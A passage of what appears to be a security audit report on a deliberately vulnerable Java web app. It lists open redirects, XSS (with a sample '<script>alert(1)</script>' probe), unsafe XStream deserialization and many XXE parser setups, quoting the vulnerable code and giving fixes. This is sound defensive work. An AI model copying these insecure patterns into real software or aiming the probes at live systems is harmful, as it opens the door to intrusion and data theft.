- **Explanation**: The attacker-controlled `url` parameter is written verbatim into the `Location` header of a 301 response. Any external URL can be used, so the application becomes an open redirector. A 301 is also cacheable by browsers/proxies, which can amplify the impact by persisting the redirect to the attacker's site.

### [HIGH] Open redirect via sendRedirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with the raw user-supplied parameter, so the response redirects to any attacker-chosen URL. This is a classic open redirect, usable for phishing and for bypassing same-origin assumptions in the application.

### [MEDIUM] Arbitrary internal forward to unprotected paths
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:68`
- **CWE**: CWE-639
- **Evidence**:
```
String url = request.getParameter("url");
RequestDispatcher rd = request.getRequestDispatcher(url);
try {
    rd.forward(request, response);
} catch (Exception e) {
    e.printStackTrace();
}
```
- **Explanation**: The attacker controls the target path of the forward. The request is dispatched to an arbitrary internal resource within the application, and authorization decisions are typically evaluated against the original `/urlRedirect/forward` URI rather than the forwarded target. An attacker can therefore reach internal/sensitive endpoints (e.g. admin or data paths) that are not intended to be directly reachable, bypassing URL-based access controls. The exception is swallowed and printed, which also hides failures.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The `xss` request parameter is returned verbatim in the response body with no output encoding or sanitization. An attacker can craft a URL such as `/xss/reflect?xss=<script>alert(1)</script>` and, when the response is rendered as HTML (or the endpoint is used in a context where the content type is not strictly `text/plain`), arbitrary script executes in the victim's browser, enabling session theft, phishing, or client-side actions.

### [HIGH] Stored XSS via unescaped cookie value
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
```
- **Explanation**: The attacker-controlled `xss` parameter is written into a cookie without encoding or validation. The value persists in the browser and is later read back and returned by `/stored/show`, allowing persistent injection of script content that executes in subsequent responses.

### [HIGH] Stored XSS via unescaped cookie value returned in response
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/stored/show")
@ResponseBody
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The cookie value set by `/stored/store` is read back and returned unescaped. Any script payload stored in the cookie is reflected into the response, executing in the browser of any user who visits `/stored/show`, making the stored payload persistent across sessions.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Unsafe XStream deserialization with AnyTypePermission.ANY enabling remote code execution
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java:28`
- **CWE**: CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
        XStream xstream = new XStream(new DomDriver());
        xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
        xstream.fromXML(xml);
```
- **Explanation**: The endpoint reads the raw request body and deserializes it with XStream while granting `AnyTypePermission.ANY`, which permits deserialization of arbitrary classes. An unauthenticated attacker can POST a crafted XML payload (e.g., a gadget chain such as `java.lang.ProcessBuilder`/`Runtime` or other known XStream gadgets) to `/xstream` and achieve arbitrary code execution in the application JVM. The comment even notes that this defeats the version-based fix (xstream >= 1.4.11), so upgrading the library alone does not protect this endpoint. The fix is to remove `AnyTypePermission.ANY`, restrict permitted types (or use a whitelist), and avoid deserializing untrusted XML with XStream.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE via XMLReaderFactory without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:53`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The request body is parsed as XML with no disallow-doctype-decl / external-entity restrictions. An attacker can submit a DOCTYPE with external general/parameter entities to read local files or trigger out-of-band requests.

### [HIGH] XXE via jdom2 SAXBuilder without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:92`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: Untrusted XML is parsed with default entity-processing behavior, allowing external entity expansion and file disclosure/SSRF.

### [HIGH] XXE via dom4j SAXReader without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:129`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: Default SAXReader processes external entities; attacker-controlled XML can exfiltrate local files or make internal requests.

### [HIGH] XXE via SAXParserFactory without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:166`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: No features are set on the factory, so external entities are processed; attacker-supplied XML can read local files or trigger out-of-band requests.

### [HIGH] XXE via Digester without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:204`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: Digester parses attacker-controlled XML with default entity handling, enabling external entity expansion and file disclosure.

### [HIGH] XXE via DocumentBuilderFactory with response of parsed content
- **File**: `src/main/java/org/joychou/controller/XXE.java:239`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: No secure features are set; the parsed document is then serialized into the HTTP response (`buf.toString()`), giving direct, non-blind XXE file disclosure to the attacker.

### [HIGH] XXE via XInclude-enabled DocumentBuilderFactory
- **File**: `src/main/java/org/joychou/controller/XXE.java:292`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
```
- **Explanation**: XInclude is enabled with no entity/doctype restrictions, so attacker-controlled XML can include local files or remote resources; parsed content is logged/returned.

### [HIGH] XXE via SAXParserFactory-derived XMLReader without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:348`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The XMLReader is created from a default factory with no entity restrictions, allowing external entity expansion from attacker-supplied XML.

### [HIGH] XXE via DocumentHelper.parseText without disabling external entities
- **File**: `src/main/java/org/joychou/controller/XXE.java:392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: dom4j's parseText parses attacker-controlled XML with default entity processing, enabling external entity expansion and file disclosure.

### [HIGH] XXE via xmlbeam @XBRead / @ProjectedPayload payload parsing (CVE-2018-1259)
- **File**: `src/main/java/org/joychou/controller/XXE.java:420`
- **CWE**: CWE-611
- **Evidence**:
```
@PostMapping(value = "/xmlbeam/vuln")
HttpEntity<String> post(@RequestBody UserPayload user) {
```
```
@ProjectedPayload
public interface UserPayload {
    @XBRead("//userName")
    String getUserName();
}
```
- **Explanation**: The request body is bound to an XML payload via xmlbeam's XPath-based reader with no entity restrictions, allowing external entity expansion / XXE through the XML payload.

## src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java

### [HIGH] XML External Entity (XXE) injection via untrusted XLSX upload
- **File**: `src/main/java/org/joychou/controller/othervulns/ooxmlXXE.java:46`
- **CWE**: CWE-611
- **Evidence**:
```java
XSSFWorkbook wb = new XSSFWorkbook(file.getInputStream()); // xxe vuln
```
- **Explanation**: The endpoint accepts an attacker-controlled `MultipartFile` and parses it directly with `XSSFWorkbook`. With vulnerable Apache POI versions (≤ 3.10 per the file's own comment), the underlying XML parser does not disable external entity resolution, so a crafted `.xlsx` containing a malicious `[Content_Types].xml` or other XML part with a DOCTYPE/entity can cause the server to resolve external entities — enabling file disclosure (e.g., reading local files), SSRF, or denial of service. The file is never validated or sanitized before parsing, and the response reflects parsed cell content back to the caller. Fix by upgrading to POI ≥ 3.15 and/or explicitly disabling external entities/DTDs in the parser.

## src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java

### [HIGH] XML External Entity (XXE) via xlsx-streamer file upload
- **File**: `src/main/java/org/joychou/controller/othervulns/xlsxStreamerXXE.java:36`
- **CWE**: CWE-611
- **Evidence**:
```
StreamingReader.builder().open(file.getInputStream());
```
- **Explanation**: The endpoint accepts an uploaded `.xlsx` file and passes its stream directly to `StreamingReader` without disabling external entities or validating the input. With vulnerable xlsx-streamer versions (< 2.1.0), a crafted workbook can trigger XML external entity processing, allowing an attacker to read local files, exfiltrate data, or cause denial of service. The fix is to upgrade xlsx-streamer to 2.1.0+ and/or disable external entities and validate/sanitize uploads.

## src/main/java/org/joychou/security/WebSecurityConfig.java



## src/main/resources/logback-online.xml

_No vulnerabilities found._
